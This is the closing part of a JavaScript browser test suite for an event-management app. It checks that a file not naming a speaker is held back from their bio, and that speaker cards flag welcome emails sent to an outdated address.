    const notice = 'Sample AUS Pre- and Post- Decision Notice. [CREDITOR NAME] may use Automated Decision-Making Technologies to assist in determining whether you are eligible for a mortgage.';
    const real = 'Dana Biotest leads mortgage technology at Sample Bank, where she has worked for twelve years.';
    await s.page.evaluate(async ([n1, n2]) => { const db = await window.claude.use('db');
      await db.doc('people/zz-notice').set({ i: 'zz-notice', n: 'Chris Noticeperson', e: 'chris@example.org', st: { nola: { on: true, role: 'speaker', steps: {}, itok: 'zzbio1' } } });
      await db.doc('people/zz-real').set({ i: 'zz-real', n: 'Dana Biotest', e: 'dana@example.org', st: { nola: { on: true, role: 'speaker', steps: {}, itok: 'zzbio2' } } });
      const at = '2026-10-31T12:00:00Z';
      await db.doc('feeds/sm-zzbio1').set({ t: 'zzbio1', fileName: 'Draft 2_Sample Notice.txt', fileType: 'text/plain', file: n1, fileAt: at, at });
      await db.doc('feeds/sm-zzbio2').set({ t: 'zzbio2', fileName: 'Bio.txt', fileType: 'text/plain', file: n2, fileAt: at, at });
      await db.doc('feeds/speaker-mail-in').set({ items: { zzbio1: at, zzbio2: at } }); }, [b64(notice), b64(real)]);
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(9000);
    const got = await s.page.evaluate(() => { const all = window.__people.all(); const g = i => { const p = all.find(x => x.i === i) || {}; return { bio: p.bio || '', held: ((p.st || {}).nola || {}).mHold || {} }; };
      return { notice: g('zz-notice'), real: g('zz-real') }; });
    expect(!got.notice.bio && got.notice.held.bio, 'a file that does not name the speaker became their bio, or was not held: ' + JSON.stringify(got.notice));
    expect(/Dana Biotest leads mortgage technology/.test(got.real.bio), 'a real bio naming the speaker was not taken: ' + JSON.stringify(got.real));
    noErrors(s.errs); await s.close();
  });

  /* 61. The card says when the speaker email went to an address that is not theirs now (Jonna, Dec 29, 2026) */
  await check('A speaker email sent to an old address shows on the card until it is sent again or marked', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/zz-moved').set({ i: 'zz-moved', n: 'Robin Movedmail', e: 'robin@newco.example', st: { nola: { on: true, role: 'speaker', steps: {}, welcome: { at: '2026-11-23T22:34:32Z', by: 'Summit HQ (automatic)', to: 'someone@else.example', auto: true } } } });
      await db.doc('people/zz-same').set({ i: 'zz-same', n: 'Casey Samemail', e: 'Casey@Same.example', st: { nola: { on: true, role: 'speaker', steps: {}, welcome: { at: '2026-11-23T22:34:32Z', by: 'Amy', to: 'casey@same.example ' } } } }); });
    await s.page.waitForTimeout(2500); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(3000);
    const card = async id => { await s.page.evaluate(i => window.__people.open(i), id); await s.page.waitForTimeout(2000);
      return s.page.evaluate(() => [...document.querySelectorAll('.se-wrongto')].filter(n => n.offsetParent).map(n => n.textContent)); };
    const moved = await card('zz-moved');
    expect(moved.some(t => /someone@else\.example/.test(t) && /robin@newco\.example/.test(t)), 'the card did not say the speaker email went to another address: ' + JSON.stringify(moved));
    const same = await card('zz-same');
    expect(!same.some(t => /casey@same/i.test(t)), 'the same address in other letters was flagged: ' + JSON.stringify(same));
    await card('zz-moved');
    const clicked = await s.page.evaluate(() => { const b = [...document.querySelectorAll('.se-wrongto button')].find(x => x.offsetParent && x.textContent === 'It Reached Them' && /someone@else/.test(x.closest('.se-wrongto').textContent)); if (b) b.click(); return !!b; });
    expect(clicked, 'no It Reached Them button on the note');
    await s.page.waitForTimeout(2500);
    const after = await s.page.evaluate(() => { const p = window.__people.all().find(x => x.i === 'zz-moved'); return { okFor: p.st.nola.welcome.okFor, to: p.st.nola.welcome.to, shown: [...document.querySelectorAll('.se-wrongto')].some(n => /someone@else/.test(n.textContent)) }; });
    expect(after.okFor === 'robin@newco.example' && after.to === 'someone@else.example' && !after.shown, 'It Reached Them did not clear the note, or changed where it was sent: ' + JSON.stringify(after));
    noErrors(s.errs); await s.close();
  });

  await browser.close();
  const failed = results.filter(r => !r.ok);
  console.log('\n' + (results.length - failed.length) + ' of ' + results.length + ' checks passed' + (SHARD ? ' in part ' + SHARD[1] + ' of ' + SHARD[2] + ' (' + seq + ' checks in all).' : '.'));
  process.exit(failed.length ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
